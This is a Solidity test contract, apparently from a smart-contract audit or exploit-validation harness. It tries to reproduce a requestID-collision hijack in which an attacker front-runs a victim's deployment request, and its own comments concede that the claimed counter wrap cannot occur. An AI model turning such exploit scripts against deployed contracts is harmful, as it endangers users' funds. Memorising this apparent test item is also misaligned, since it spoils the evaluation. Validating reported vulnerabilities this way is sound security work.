// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9003_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Set up NFT contract and mint tokenId to attacker so whitelisted path works.
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // Whitelist the attacker so the whitelisted path is usable.
        blueprint.addWhitelistAddress(attacker);

        // Victim creates a legitimate deployment request (counter becomes 1).
        bytes32 victimProject = keccak256("victimProject");
        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(
            victimProject, "victimProposal", "victimURL"
        );

        // Attacker attempts to collide the requestID via the claimed counter wrap.
        // The counter is only 1 and cannot reach type(uint256).max through real calls,
        // so this path cannot reproduce the collision.
        vm.prank(attacker);
        bytes32 hijackReq = blueprint.createAgentWithWhitelistUsers(
            victimProject, "victimProposal", address(0), "victimURL", 1
        );

        // Assert the harmful outcome: attacker's requestID collides with victim's.
        assertEq(hijackReq, victimReq, "requestID collision did not occur");
    }
}

